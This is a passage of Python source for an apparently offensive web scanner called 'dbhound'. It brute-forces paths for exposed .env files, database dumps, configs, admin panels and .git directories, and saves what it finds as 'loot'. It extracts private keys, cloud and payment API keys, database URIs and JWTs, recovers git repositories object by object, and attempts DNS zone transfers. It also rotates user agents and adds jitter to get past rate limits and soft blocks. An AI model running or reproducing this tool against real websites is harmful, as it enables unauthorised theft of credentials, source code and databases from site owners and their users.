            stream=False, retries=None, auth=None):
        cfg = self.cfg
        if not self.budget.take():
            return None, 0.0
        st = self.state(url)
        if not st.open:
            return None, 0.0

        tries = (cfg.retries if retries is None else retries) + 1
        h = dict(cfg.headers)
        h.setdefault("User-Agent", random.choice(UA_POOL) if cfg.rotate_ua else cfg.ua)
        if headers:
            h.update(headers)

        last_el = 0.0
        for attempt in range(tries):
            self._wait_turn(st)
            with self.gsem:
                with st.sem:
                    if not self.gbucket.take():
                        return None, 0.0
                    if not st.bucket.take():
                        return None, 0.0
                    if cfg.jitter:
                        time.sleep(random.uniform(0, cfg.jitter * 0.4))
                    t0 = time.monotonic()
                    try:
                        r = self._session().request(
                            method, url, data=body, headers=h,
                            timeout=timeout or cfg.timeout, stream=stream,
                            allow_redirects=cfg.follow if follow is None else follow,
                            verify=not cfg.insecure, auth=auth)
                        el = time.monotonic() - t0
                    except requests.Timeout:
                        last_el = time.monotonic() - t0
                        self._on_error(st)
                        time.sleep(min(4.0, 0.6 * (2 ** attempt)) + random.uniform(0, 0.3))
                        continue
                    except requests.RequestException:
                        last_el = time.monotonic() - t0
                        self._on_error(st)
                        time.sleep(min(3.0, 0.4 * (2 ** attempt)))
                        continue

            self._rate_hint(st, r)
            if r.status_code in (429, 420) or (r.status_code == 503 and self._soft_ban(r)):
                self._on_throttle(st, self._retry_after(r), f"HTTP {r.status_code}")
                if attempt < tries - 1:
                    continue
            elif self._soft_ban(r) and r.status_code == 200:
                self._on_throttle(st, None, 'soft-block pattern in response body')
                return r, el
            else:
                self._on_success(st)
            return r, el

        return None, last_el

    def stats(self):
        with self.slock:
            return [{"host": s.host, "req": s.requests, "err": s.errors,
                     "throttle": s.throttles, "rps": round(s.rps, 2),
                     "open": s.open} for s in self.states.values()]

# ══════════════════════════════ ВЫВОД ══════════════════════════════

class Reporter:
    def __init__(self, quiet=False, known=None, logfile=""):
        self.items, self.lock, self.quiet = [], threading.Lock(), quiet
        self._k = set()
        self.known = known or set()
        self.logfile = logfile

    def add(self, sev, kind, url, detail="", evidence="", confidence="likely"):
        with self.lock:
            k = (kind, url)
            if k in self._k:
                return
            self._k.add(k)
            item = {"severity": sev, "kind": kind, "url": url,
                    "detail": detail, "evidence": (evidence or "")[:900],
                    "confidence": confidence,
                    "new": bool(self.known) and k not in self.known}
            self.items.append(item)
            if not self.quiet:
                flag = f"{C['W']}[NEW]{C['R']} " if item["new"] else ""
                print(f"{flag}{C.get(sev, '')}[{sev:4}]{C['R']} {C['DIM']}{kind:18}{C['R']} {url}")
                if detail:
                    print(f"        {C['DIM']}{detail}{C['R']}")
            if self.logfile:
                try:
                    with open(self.logfile, "a", encoding="utf-8") as lf:
                        lf.write(f"{sev}\t{confidence}\t{kind}\t{url}\t{detail}\n")
                except OSError:
                    pass

    def dump_json(self, path):
        order = {"CRIT": 0, "HIGH": 1, "MED": 2, "LOW": 3, "INFO": 4}
        data = sorted(self.items, key=lambda i: (order.get(i["severity"], 9),
                                                not i["new"], i["kind"]))
        with open(path, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False, indent=2)
        return path

    def dump_html(self, path, root):
        order = {"CRIT": 0, "HIGH": 1, "MED": 2, "LOW": 3, "INFO": 4}
        col = {"CRIT": "#ff4d4d", "HIGH": "#ff7b54", "MED": "#ffc857",
               "LOW": "#4fc3f7", "INFO": "#b0bec5"}
        data = sorted(self.items, key=lambda i: (order.get(i["severity"], 9),
                                                not i["new"], i["kind"]))
        cnt = {}
        for i in data:
            cnt[i["severity"]] = cnt.get(i["severity"], 0) + 1
        rows = []
        for i in data:
            ev = htmllib.escape(i["evidence"]) if i["evidence"] else ""
            rows.append(
                f'<tr class="{"new" if i["new"] else ""}">'
                f'<td style="color:{col.get(i["severity"], "#ccc")};font-weight:700">'
                f'{htmllib.escape(i["severity"])}</td>'
                f'<td>{htmllib.escape(i["confidence"])}</td>'
                f'<td>{htmllib.escape(i["kind"])}</td>'
                f'<td><a href="{htmllib.escape(i["url"])}">{htmllib.escape(i["url"])}</a>'
                f'<div class="d">{htmllib.escape(i["detail"])}</div>'
                f'{f"<pre>{ev}</pre>" if ev else ""}</td></tr>')
        summary = " ".join(f'<span class="s" style="background:{col[s]}">{s}: {cnt[s]}</span>'
                           for s in ("CRIT", "HIGH", "MED", "LOW", "INFO") if s in cnt)
        doc = f"""<!doctype html><meta charset="utf-8">
<title>dbhound — {htmllib.escape(root)}</title>
<style>
body{{background:#14161a;color:#d6dae0;font:13px/1.45 ui-monospace,Consolas,monospace;margin:24px}}
h1{{font-size:17px;font-weight:600;color:#8fe3ff}}
.s{{padding:2px 8px;border-radius:3px;color:#10131a;font-weight:700;margin-right:6px}}
table{{border-collapse:collapse;width:100%;margin-top:16px}}
td{{border-bottom:1px solid #24272e;padding:7px 9px;vertical-align:top}}
tr.new{{background:#1d2320}}
a{{color:#7fd1ff;text-decoration:none}}
.d{{color:#8d959f;font-size:12px;margin-top:2px}}
pre{{background:#0d0f12;border-left:2px solid #3a4048;padding:6px 9px;margin:6px 0 0;
white-space:pre-wrap;word-break:break-all;color:#b7c4cf;font-size:11.5px}}
</style>
<h1>dbhound — {htmllib.escape(root)}</h1>
<div>{summary or 'no findings'}</div><table>{"".join(rows)}</table>"""
        with open(path, "w", encoding="utf-8") as f:
            f.write(doc)
        return path

# ══════════════════════════════ ДОБЫЧА ══════════════════════════════

MAGIC = [(b"SQLite format 3\x00", "sqlite", ".sqlite"), (b"PK\x03\x04", "zip", ".zip"),
         (b"\x1f\x8b", "gzip", ".gz"), (b"BZh", "bzip2", ".bz2"),
         (b"7z\xbc\xaf\x27\x1c", "7z", ".7z"), (b"Rar!\x1a\x07", "rar", ".rar"),
         (b"<?xml", "xml", ".xml"), (b"-----BEGIN", "pem", ".pem"),
         (b"\x00\x00\x00\x0cjP  ", "jpx", ".jp2")]

DUMP_MARK = re.compile(rb"(?i)(-- MySQL dump|-- PostgreSQL database dump|INSERT INTO `|CREATE TABLE `)")


def shannon(s):
    if not s:
        return 0.0
    freq = {}
    for ch in s:
        freq[ch] = freq.get(ch, 0) + 1
    n = len(s)
    return -sum((c / n) * math.log2(c / n) for c in freq.values())


def sniff(content, ctype, url):
    head = content[:4096]
    ctype = (ctype or "").split(";")[0].strip().lower()
    ext = os.path.splitext(urlparse(url).path)[1].lower()

    for magic, kind, mext in MAGIC:
        if head.startswith(magic):
            if kind == "gzip":
                try:
                    dec = zlib.decompressobj(47).decompress(head, 8192)
                    if dec.startswith(b"SQLite format 3\x00"):
                        return True, "sqlite-gz", ".sqlite.gz"
                    if DUMP_MARK.search(dec):
                        return True, "sql-dump-gz", ".sql.gz"
                except Exception:
                    pass
            return True, kind, (ext if ext in DL_EXTS else mext)

    if head.lstrip()[:1] in (b"{", b"["):
        try:
            json.loads(content[:200000].decode("utf-8", "ignore"))
            return True, "json", (ext if ext in DL_EXTS else ".json")
        except Exception:
            pass

    if DUMP_MARK.search(head):
        return True, "sql-dump", ".sql"

    if ctype.startswith("text/html") or head.lstrip()[:15].lower().startswith(b"<!doctype html"):
        if ext in (".sql", ".db", ".json", ".bak", ".old", ".env", ".gitignore",
                   ".dockerignore", ".yml", ".yaml") and len(content) > 128:
            return True, "html-errorpage", ext
        return False, "html", ".html"

    if ctype in DL_CTYPES or ext in DL_EXTS:
        return True, "text", (ext or ".txt")

    return False, "unknown", ext or ".bin"


def extract_secrets(content):
    txt = content[:500000].decode("utf-8", "ignore")
    hits = []
    for name, rx in SECRET_RE:
        for m in rx.finditer(txt):
            hits.append((name, m.group(0)[:160]))
            if len(hits) >= 15:
                return hits
    return hits


def git_index_names(data):
    'File names from .git/index reveal repository structure without downloading objects.'
    out = []
    if not data.startswith(b"DIRC") or len(data) < 12:
        return out
    try:
        n = struct.unpack(">I", data[8:12])[0]
    except struct.error:
        return out
    off = 12
    for _ in range(min(n, 5000)):
        if off + 62 > len(data):
            break
        start = off
        off += 62
        end = data.find(b"\x00", off)
        if end < 0:
            break
        name = data[off:end].decode("utf-8", "ignore")
        if name:
            out.append(name)
        off = end + 1
        while (off - start) % 8:
            off += 1
    return out


class Loot:
    def __init__(self, cfg, rep, eng):
        self.cfg, self.rep, self.eng = cfg, rep, eng
        self.dir = os.path.abspath(cfg.outdir)
        self.manifest = os.path.join(self.dir, "manifest.jsonl")
        self.hashes, self.lock = {}, threading.Lock()
        self.saved = self.bytes = 0
        os.makedirs(self.dir, exist_ok=True)

    def _path(self, url, ext):
        p = urlparse(url)
        host = re.sub(r"[^A-Za-z0-9._-]", "_", p.netloc)[:80]
        rel = p.path.strip("/").replace("/", "_") or "index"
        rel = re.sub(r"[^A-Za-z0-9._-]", "_", rel)[:110]
        if p.query:
            rel += "_" + re.sub(r"[^A-Za-z0-9._-]", "_", p.query)[:40]
        if not rel.endswith(ext):
            rel += ext
        return os.path.join(self.dir, host, rel)

    def save(self, url, content, ctype, tag):
        if not self.cfg.download or not content:
            return
        ok, kind, ext = sniff(content, ctype, url)
        if not ok and not self.cfg.download_all:
            return
        if len(content) > self.cfg.max_file:
            content = content[:self.cfg.max_file]
            kind += "+trunc"
        digest = hashlib.sha256(content).hexdigest()
        with self.lock:
            if digest in self.hashes:
                return
            self.hashes[digest] = url
            dest = self._path(url, ext)
            os.makedirs(os.path.dirname(dest), exist_ok=True)
        try:
            with open(dest, "wb") as f:
                f.write(content)
        except OSError:
            return

        rec = {"url": url, "tag": tag, "kind": kind, "size": len(content),
               "sha256": digest, "path": os.path.relpath(dest, self.dir), "secrets": []}

        if len(content) <= 4000000:
            if kind.startswith("sql"):
                t = content.decode("utf-8", "ignore")
                rec["tables"] = len(re.findall(r"(?i)CREATE TABLE", t))
                rec["rows"] = len(re.findall(r"(?i)INSERT INTO", t))
            if kind == "json":
                try:
                    rec["json_keys"] = len(json.loads(content.decode("utf-8", "ignore")))
                except Exception:
                    pass
            rec["secrets"] = extract_secrets(content)
            if kind == "text":
                sample = content[:20000].decode("utf-8", "ignore")
                if shannon(sample) > 5.2 and len(sample) > 500:
                    rec["high_entropy"] = True

        with self.lock:
            self.saved += 1
            self.bytes += len(content)
            with open(self.manifest, "a", encoding="utf-8") as mf:
                mf.write(json.dumps(rec, ensure_ascii=False) + "\n")

        print(f"{C['DL']}[DL  ]{C['R']} {kind:16} {len(content):>9}b {url}")
        sev = "CRIT" if kind.startswith(("sql", "sqlite")) else "HIGH"
        extra = f"tables: {rec['tables']}" if rec.get("tables") else ""
        if rec["secrets"]:
            extra += (" | " if extra else "") + ", ".join(n for n, _ in rec["secrets"][:4])
        self.rep.add(sev, "loot-" + kind, url, extra, os.path.relpath(dest, self.dir), "confirmed")
        for n, v in rec["secrets"][:5]:
            if n in ("private-key", "aws-access-key", "db-uri", "jwt", "stripe-key"):
                self.rep.add("HIGH", "secret-" + n, url, v[:130], confidence="confirmed")

    def raw(self, relpath, content):
        'Save bytes under a relative path (used for .git recovery).'
        dest = os.path.join(self.dir, relpath)
        os.makedirs(os.path.dirname(dest), exist_ok=True)
        try:
            with open(dest, "wb") as f:
                f.write(content)
            return True
        except OSError:
            return False

    def grab(self, url, tag):
        if not self.cfg.download:
            return
        r, _ = self.eng.req("GET", url, stream=True, timeout=self.cfg.timeout * 2)
        if r is None or r.status_code != 200:
            return
        buf = bytearray()
        try:
            for chunk in r.iter_content(65536):
                buf += chunk
                if len(buf) >= self.cfg.max_file:
                    break
        except requests.RequestException:
            return
        finally:
            r.close()
        self.save(url, bytes(buf), r.headers.get("Content-Type", ""), tag)

# ══════════════════════════════ АНАЛИЗАТОРЫ ══════════════════════════════

TECH_HINTS = [
    (r"wp-content|wp-includes", "WordPress"),
    (r"drupal", "Drupal"),
    (r"joomla", "Joomla"),
    (r"laravel|_ignition|csrf-token", "Laravel"),
    (r"symfony|_profiler", "Symfony"),
    (r"django|csrfmiddlewaretoken", "Django"),
    (r"__next_data__|_next/static", "Next.js"),
    (r"__nuxt|_nuxt/", "Nuxt"),
    (r"ng-version|angular", "Angular"),
    (r"react|__react", "React"),
    (r"vue\.js|__vue", "Vue"),
    (r"x-powered-by: express", "Express"),
    (r"jsessionid", "Java"),
    (r"phpsessid", "PHP"),
    (r"asp\.net|__viewstate", "ASP.NET"),
    (r"rails|authenticity_token", "Rails"),
    (r"grafana", "Grafana"),
    (r"kibana", "Kibana"),
    (r"jenkins", "Jenkins"),
    (r"phpmyadmin", "phpMyAdmin"),
    (r"swagger", "Swagger UI"),
]


def fingerprint(r):
    blob = ""
    try:
        blob = (r.headers.get("X-Powered-By", "") + " " + r.headers.get("Server", "") + " "
                + " ".join(f"{k}={v}" for k, v in r.cookies.items()) + " "
                + (r.text[:20000] if r.text else "")).lower()
    except Exception:
        pass
    found = []
    for rx, name in TECH_HINTS:
        if re.search(rx, blob):
            found.append(name)
    return sorted(set(found))


def decode_jwt(tok):
    try:
        parts = tok.split(".")
        if len(parts) != 3:
            return None
        pad = lambda s: s + "=" * (-len(s) % 4)
        hdr = json.loads(base64.urlsafe_b64decode(pad(parts[0])))
        pay = json.loads(base64.urlsafe_b64decode(pad(parts[1])))
        return hdr, pay
    except Exception:
        return None


def csp_hosts(value):
    out = set()
    for m in re.finditer(r"(?:https?:)?//([\w.-]+)", value or ""):
        out.add(m.group(1).lower())
    for m in re.finditer(r"(?<![/\w])([a-z0-9-]+\.)+[a-z]{2,}", (value or "").lower()):
        out.add(m.group(0))
    return out


def dsstore_entries(data):
    out = set()
    for m in re.finditer(rb"[\x20-\x7e]{4,120}", data):
        s = m.group(0).decode("ascii", "ignore")
        if "." in s and "/" not in s and not s.startswith("."):
            out.add(s)
    return sorted(out)[:300]

# ══════════════════════════════ DNS ══════════════════════════════

DNS_SERVERS = ["1.1.1.1", "9.9.9.9", "8.8.8.8"]
DOH_ENDPOINTS = ["https://cloudflare-dns.com/dns-query", "https://dns.google/resolve"]
_dns_cache = {}
_dns_lock = threading.Lock()


def _dns_name(data, off):
    parts, jumped, next_off, hops = [], False, off, 0
    while True:
        if off >= len(data):
            break
        ln = data[off]
        if ln == 0:
            off += 1
            if not jumped:
                next_off = off
            break
        if ln & 0xC0 == 0xC0:
            if off + 1 >= len(data):
                break
            ptr = ((ln & 0x3F) << 8) | data[off + 1]
            if not jumped:
                next_off, jumped = off + 2, True
            off = ptr
            hops += 1
            if hops > 16:
                break
            continue
        parts.append(data[off + 1:off + 1 + ln].decode("utf-8", "ignore"))
        off += 1 + ln
        if not jumped:
            next_off = off
    return ".".join(parts), next_off


def _dns_parse(data):
    res = []
    if len(data) < 12:
        return res
    try:
        _tid, _flags, qd, an, _ns, _ar = struct.unpack(">HHHHHH", data[:12])
    except struct.error:
        return res
    if qd > 64 or an > 512:
        return res
    off = 12
    for _ in range(qd):
        _, off = _dns_name(data, off)
        off += 4
        if off > len(data):
            return res
    for _ in range(an):
        name, off = _dns_name(data, off)
        if off + 10 > len(data):
            break
        rtype, _cls, _ttl, rdlen = struct.unpack(">HHIH", data[off:off + 10])
        off += 10
        if off + rdlen > len(data):
            break
        rd = data[off:off + rdlen]
        start = off
        off += rdlen
        if rtype == 1 and rdlen == 4:
            res.append((1, name, ".".join(str(b) for b in rd)))
        elif rtype == 5:
            tgt, _ = _dns_name(data, start)
            res.append((5, name, tgt.rstrip(".")))
        elif rtype == 2:
            ns, _ = _dns_name(data, start)
            res.append((2, name, ns.rstrip(".")))
        elif rtype == 16:
            txt, i = "", 0
            while i < len(rd):
                ln = rd[i]
                txt += rd[i + 1:i + 1 + ln].decode("utf-8", "ignore")
                i += 1 + ln
            res.append((16, name, txt))
    return res


def dns_udp(name, qtype, server, timeout=3.5):
    tid = random.randint(0, 65535)
    pkt = struct.pack(">HHHHHH", tid, 0x0100, 1, 0, 0, 0)
    for part in name.rstrip(".").split("."):
        b = part.encode()[:63]
        pkt += bytes([len(b)]) + b
    pkt += b"\x00" + struct.pack(">HH", qtype, 1)
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.settimeout(timeout)
        s.sendto(pkt, (server, 53))
        data, _ = s.recvfrom(4096)
        s.close()
    except Exception:
        return []
    if len(data) < 12 or struct.unpack(">H", data[:2])[0] != tid:
        return []
    return _dns_parse(data)


def dns_doh(name, qtype, timeout=6.0):
    tname = {1: "A", 5: "CNAME", 2: "NS", 16: "TXT"}.get(qtype, "A")
    for url in DOH_ENDPOINTS:
        try:
            r = requests.get(url, params={"name": name, "type": tname},
                             headers={"Accept": "application/dns-json"},
                             timeout=timeout, verify=False)
            if r.status_code != 200:
                continue
            ans = r.json().get("Answer") or []
            out = [str(a.get("data", "")).rstrip(".") for a in ans if a.get("type") == qtype]
            if out:
                return out
        except Exception:
            continue
    return []


def dns_query(name, qtype, timeout=3.5):
    for srv in DNS_SERVERS:
        got = dns_udp(name, qtype, srv, timeout)
        if got:
            return got
    return dns_doh(name, qtype)


def resolve_all(h, rtype=1, use_cache=True):
    key = (h.lower(), rtype)
    if use_cache:
        with _dns_lock:
            if key in _dns_cache:
                return _dns_cache[key]

    out = [v for t, _, v in dns_query(h, rtype) if t == rtype]

    if not out and rtype == 1:
        try:
            out = list({ai[4][0] for ai in socket.getaddrinfo(h, None, socket.AF_INET)})
        except Exception:
            out = []

    if use_cache:
        with _dns_lock:
            _dns_cache[key] = out
    return out


def cname_chain(h, depth=5):
    chain, cur = [], h
    for _ in range(depth):
        nxt = resolve_all(cur, 5)
        if not nxt:
            break
        cur = nxt[0].rstrip(".")
        if cur in chain:
            break
        chain.append(cur)
    return chain


def axfr(zone, ns):
    tid = random.randint(0, 65535)
    pkt = struct.pack(">HHHHHH", tid, 0x0100, 1, 0, 0, 0)
    for part in zone.rstrip(".").split("."):
        b = part.encode()[:63]
        pkt += bytes([len(b)]) + b
    pkt += b"\x00" + struct.pack(">HH", 252, 1)
    recs = []
    try:
        s = socket.create_connection((ns, 53), timeout=8)
        s.sendall(struct.pack(">H", len(pkt)) + pkt)
        end = time.time() + 8
        buf = b""
        while time.time() < end:
            try:
                chunk = s.recv(8192)
            except socket.timeout:
                break
            if not chunk:
                break
            buf += chunk
        s.close()
        i = 0
        while i + 2 <= len(buf):
            ln = struct.unpack(">H", buf[i:i + 2])[0]
            recs += _dns_parse(buf[i + 2:i + 2 + ln])
            i += 2 + ln
            if len(recs) > 3000:
                break
    except Exception:
        return []
    return recs

# ══════════════════════════════ СКАНЕР ══════════════════════════════

class Scan:
    def __init__(self, cfg, eng, rep, loot):
        self.cfg, self.eng, self.rep, self.loot = cfg, eng, rep, loot
        self.soft = {}
        self.soft_hash = {}
        self.found = {}
        self.new_paths = {}
        self.inj_budget = 900
        self.lfi_budget = 260

    # ── инфраструктура ──
    def _seen(self, method, url):
        with self.cfg.lock:
            k = (method, url)
            if k in self.cfg.seen:
                return False
            self.cfg.seen.add(k)
            return True

    @staticmethod
    def _sig(r):
        if r is None:
            return (0, 0, "")
        body = r.content or b""
        flat = re.sub(rb"\s+", b" ", body[:200000])
        return (r.status_code, len(body), hashlib.sha256(flat).hexdigest()[:16])

    def _interesting(self, base, r):
        if r is None:
            return False
        if r.status_code not in (200, 201, 202, 203, 204, 206, 301, 302, 303, 307, 308,
                                 400, 401, 403, 405, 500, 501, 502, 503):
            return False
        sig = self._sig(r)
        if sig[2] in self.soft_hash.get(base, set()) and r.status_code not in (301, 302, 401, 403):
            return False
        if (r.status_code, len(r.content or b"") // 32) in self.soft.get(base, set()) \
                and r.status_code not in (301, 302, 401, 403):
            return False
        return True

    def soft404(self, base):
        self.soft[base] = set()
        self.soft_hash[base] = set()
        for _ in range(3):
            r, _ = self.eng.req("GET", jn(base, "/" + rnd(14) + ".html"))
            if r is None:
                continue
            self.soft[base].add((r.status_code, len(r.content or b"") // 32))
            self.soft_hash[base].add(self._sig(r)[2])

    def check(self, base, url, tag, sev, save=True, confidence="likely"):
        if not self._seen("GET", url):
            return None
        r, _ = self.eng.req("GET", url)
        if not self._interesting(base, r):
            return r
        ln = len(r.content or b"")
        snip = re.sub(r"\s+", " ", btext(r))[:200]
        if r.status_code in (200, 201):
            ext = os.path.splitext(urlparse(url).path)[1].lower()
            ct = r.headers.get("Content-Type", "")
            if save and (ext in DL_EXTS or ct.split(";")[0].strip().lower() in DL_CTYPES
                         or self.cfg.download_all):
                if ln <= self.cfg.inline_cap:
                    self.loot.save(url, r.content, ct, tag)
                else:
                    self.loot.grab(url, tag)
            else:
                self.rep.add(sev, tag, url, f"len={ln}", snip, confidence)
            self.found.setdefault(base, []).append(url)
        elif r.status_code in (401, 403):
            self.rep.add("MED", tag + "-prot", url, f"status={r.status_code}",
                         confidence="confirmed")
            self.found.setdefault(base, []).append(url)
        elif r.status_code == 405:
            self.rep.add("LOW", tag + "-405", url, 'endpoint exists', confidence="confirmed")
        elif r.status_code >= 500:
            self.rep.add("LOW", tag + "-500", url, 'server error')
        return r

    def scan_list(self, base, cands, tag, sev, save=True):
        def w(p):
            if self.eng.budget.stopped:
                return
            self.check(base, jn(base, p), tag, sev, save)
        with ThreadPoolExecutor(max_workers=self.cfg.host_conc * 2) as ex:
            list(ex.map(w, sorted(set(cands))))

    # ── 1. проба и отпечаток ──
    def m_probe(self, base):
        r, _ = self.eng.req("GET", base)
        if r is None:
            return False
        t = re.search(r"(?is)<title[^>]*>(.{0,140}?)</title>", btext(r))
        title = re.sub(r"\s+", " ", t.group(1)).strip() if t else ""
        tech = fingerprint(r)
        self.rep.add("INFO", "alive", base, f"{r.status_code} {title[:70]}", confidence="confirmed")
        if tech:
            self.rep.add("INFO", "tech", base, ", ".join(tech), confidence="confirmed")
        self.soft404(base)
        self.found.setdefault(base, []).append(base)
        return True

    def m_headers(self, base):
        r, _ = self.eng.req("GET", base)
        if r is None:
            return
        missing = [h for h in SECURITY_HEADERS if h not in r.headers]
        if missing:
            self.rep.add("LOW", "headers-missing", base, ", ".join(missing), confidence="confirmed")
        csp = r.headers.get("content-security-policy", "")
        if csp:
            hosts = csp_hosts(csp)
            if hosts:
                self.rep.add("INFO", "csp-hosts", base, ", ".join(sorted(hosts))[:200])
            if "unsafe-inline" in csp:
                self.rep.add("LOW", "csp-unsafe-inline", base, 'weak CSP')
        for h in ("X-Powered-By", "Server", "X-Generator", "X-AspNet-Version", "Via", "X-Varnish"):
            if h in r.headers:
                self.rep.add("INFO", "tech-header", base, f"{h}: {r.headers[h][:60]}",
                             confidence="confirmed")
        srv = (r.headers.get("Server", "") + " " + r.headers.get("CF-RAY", "")).lower()
        for w in WAF_SIGNATURES:
            if w in srv:
                self.rep.add("INFO", "waf", base, w, confidence="confirmed")
                break

    def m_cookies(self, base):
        r, _ = self.eng.req("GET", base)
        if r is None:
            return
        for ck in r.cookies:
            issues = []
            if not ck.secure:
                issues.append('missing Secure')
            if not ck.has_nonstandard_attr("HttpOnly"):
                issues.append('missing HttpOnly')
            same = ck.get_nonstandard_attr("SameSite") or ""
            if same.lower() in ("", "none"):
                issues.append("SameSite=" + (same or 'no'))
            if issues:
                self.rep.add("LOW", "cookie", base, f"{ck.name}: " + ", ".join(issues),
                             confidence="confirmed")

    def m_jwt(self, base):
        r, _ = self.eng.req("GET", base)
        if r is None:
            return
        blob = btext(r) + json.dumps(dict(r.headers))
        for tok in set(re.findall(r"eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{5,}", blob)):
            dec = decode_jwt(tok)
            if not dec:
                continue
            hdr, pay = dec
            self.rep.add("MED", "jwt", base, f"alg={hdr.get('alg')} payload={json.dumps(pay)[:200]}",
                         confidence="confirmed")
            if hdr.get("alg") == "none":
                self.rep.add("HIGH", "jwt-none", base, 'algorithm none', confidence="confirmed")

    def m_robots(self, base):
        extra = []
        for f in ("robots.txt", "sitemap.xml", "sitemap_index.xml"):
            r, _ = self.eng.req("GET", jn(base, f))
            if r is None or r.status_code != 200:
                continue
            txt = btext(r)
            for m in re.finditer(r"(?:Disallow|Allow):\s*(\S+)", txt):
                extra.append(m.group(1))
            for m in re.finditer(r"<loc>\s*([^<\s]+)", txt):
                p = urlparse(m.group(1)).path
                if p:
                    extra.append(p)
            self.loot.save(jn(base, f), r.content, "text/plain", "robots")
        extra = sorted({e for e in extra if len(e) > 1})[:300]
        if extra:
            self.rep.add("INFO", "harvest", base, f"paths from robots/sitemap: {len(extra)}",
                         confidence="confirmed")
            self.scan_list(base, extra, "robots-path", "LOW")
        return extra

    def m_wellknown(self, base):
        for p in (".well-known/security.txt", "humans.txt", "crossdomain.xml",
                  "clientaccesspolicy.xml", ".well-known/assetlinks.json"):
            self.check(base, jn(base, p), "wellknown", "LOW")

    # ── 2. .env ──
    def m_env(self, base):
        cands = list(ENV_ROOT)
        for d in ENV_DIRS:
            d = d.rstrip("/")
            cands.append(d + "/.env")
        for d in ENV_DIRS[:200]:
            d = d.rstrip("/")
            for s in (".local", ".bak", ".old", ".save", ".prod", ".dev", ".production",
                      ".staging", ".test", ".example", ".swp", "~", ".backup", ".dist"):
                cands.append(f"{d}/.env{s}")
        for u in self.found.get(base, [])[:50]:
            p = urlparse(u).path
            if p.endswith("/"):
                cands += [p + ".env", p + ".env.bak", p + ".env.local"]
        self.scan_list(base, cands, "env", "CRIT")

    # ── 3. gitignore ──
    def m_gitignore(self, base):
        pats = []
        for f in IGNORE_FILES:
            u = jn(base, f)
            r, _ = self.eng.req("GET", u)
            if r is None or r.status_code != 200:
                continue
            txt = btext(r)
            if not txt.strip() or "<html" in txt[:200].lower():
                continue
            self.loot.save(u, r.content, r.headers.get("Content-Type", ""), "ignore")
            n = 0
            for line in txt.splitlines():
                line = line.strip()
                if not line or line.startswith("#") or line.startswith("!"):
                    continue
                line = line.lstrip("/")
                if line.startswith("**/"):
                    line = line[3:]
                pats.append(line)
                n += 1
            self.rep.add("HIGH", "ignore-file", u, f"{n} patterns", confidence="confirmed")

        if not pats:
            return
        pool = DUMP_NAMES + ["config", "settings", "database", "credentials", "secrets",
                             "app", "server", "local", "production", "backup", "dump"]
        cands = []
        for p in dict.fromkeys(pats):
            if p.endswith("/"):
                p = p.rstrip("/")
            if "*" in p:
                ext = os.path.splitext(p.split("*")[-1])[1]
                prefix = p.split("*")[0]
                if ext:
                    for n in pool[:40]:
                        cands.append(prefix + n + ext if prefix and not prefix.endswith("/")
                                     else jn(prefix, n + ext))
                else:
                    for n in pool[:18]:
                        cands += [jn(prefix, n), jn(prefix, n + ".env")]
            else:
                cands.append(p)
                if "." not in p.rsplit("/", 1)[-1]:
                    cands += [p + "/.env", p + "/"]
        cands = [c for c in cands if c and ".." not in c][:1500]
        self.rep.add("INFO", "gitignore-expand", base, f"candidates: {len(cands)}",
                     confidence="confirmed")
        self.scan_list(base, cands, "ignored", "HIGH")

    # ── 4. дампы/конфиги/админки/vcs ──
    def m_dumps(self, base):
        host = urlparse(base).netloc.split(":")[0]
        names = set(DUMP_NAMES) | {host, host.replace(".", "_"), host.split(".")[0]}
        c = []
        for n in names:
            for e in DUMP_EXTS:
                c += [n + e, "db/" + n + e, "backup/" + n + e, "dumps/" + n + e,
                      "sql/" + n + e, "backups/" + n + e, "data/" + n + e]
        self.scan_list(base, c, "dump", "CRIT")

    def m_config(self, base):
        self.scan_list(base, CONFIG_FILES, "config", "HIGH")

    def m_admin(self, base):
        self.scan_list(base, ADMIN_PATHS, "admin", "HIGH")

    def m_vcs(self, base):
        for p in VCS:
            u = jn(base, p)
            r, _ = self.eng.req("GET", u)
            if r is None or r.status_code != 200:
                continue
            txt = btext(r)
            if p == ".git/HEAD" and not txt.startswith("ref:"):
                continue
            if p == ".git/config" and "[core]" not in txt:
                continue
            if "<html" in txt[:200].lower() and p not in (".gitignore", ".dockerignore",
                                                          ".gitmodules", ".gitattributes"):
                continue
            self.rep.add("HIGH", "vcs", u, f"len={len(r.content or b'')}", confidence="confirmed")
            self.loot.save(u, r.content, r.headers.get("Content-Type", ""), "vcs")
            if p == ".DS_Store":
                for name in dsstore_entries(r.content or b"")[:200]:
                    self.new_paths.setdefault(base, set()).add(name)
            if p == ".git/index":
                for name in git_index_names(r.content or b"")[:600]:
                    self.new_paths.setdefault(base, set()).add(name)

    def m_git_dump(self, base):
        'Recover .git: HEAD → ref → commit → tree → blob, writing recovered files to disk.'
        head, _ = self.eng.req("GET", jn(base, ".git/HEAD"))
        if head is None or head.status_code != 200:
            return
        ref = btext(head).strip()
        sha = None
        if ref.startswith("ref:"):
            refname = ref.split(":", 1)[1].strip()
            rr, _ = self.eng.req("GET", jn(base, ".git/" + refname))
            if rr is not None and rr.status_code == 200 and re.fullmatch(r"[0-9a-f]{40}",
                                                                        btext(rr).strip()):
                sha = btext(rr).strip()
            if not sha:
                pr, _ = self.eng.req("GET", jn(base, ".git/packed-refs"))
                if pr is not None and pr.status_code == 200:
                    m = re.search(r"([0-9a-f]{40})\s+" + re.escape(refname), btext(pr))
                    if m:
                        sha = m.group(1)
        elif re.fullmatch(r"[0-9a-f]{40}", ref):
            sha = ref
        if not sha:
            self.rep.add("MED", "git-partial", jn(base, ".git/HEAD"),
                         'HEAD succeeded; download URL was not recovered', confidence="confirmed")
            return

        host = re.sub(r"[^A-Za-z0-9._-]", "_", urlparse(base).netloc)[:60]
        gdir = os.path.join(host, "git")
        self.loot.raw(os.path.join(gdir, "HEAD"), f"ref: {ref[4:].strip()}\n".encode()
                      if ref.startswith("ref:") else ref.encode() + b"\n")
        cfg_r, _ = self.eng.req("GET", jn(base, ".git/config"))
        if cfg_r is not None and cfg_r.status_code == 200:
            self.loot.raw(os.path.join(gdir, "config"), cfg_r.content)

        def obj(sha_, limit=1 << 21):
            u = jn(base, f".git/objects/{sha_[:2]}/{sha_[2:]}")
            r, _ = self.eng.req("GET", u)
            if r is None or r.status_code != 200 or not r.content:
                return None
            try:
                raw = zlib.decompress(r.content)
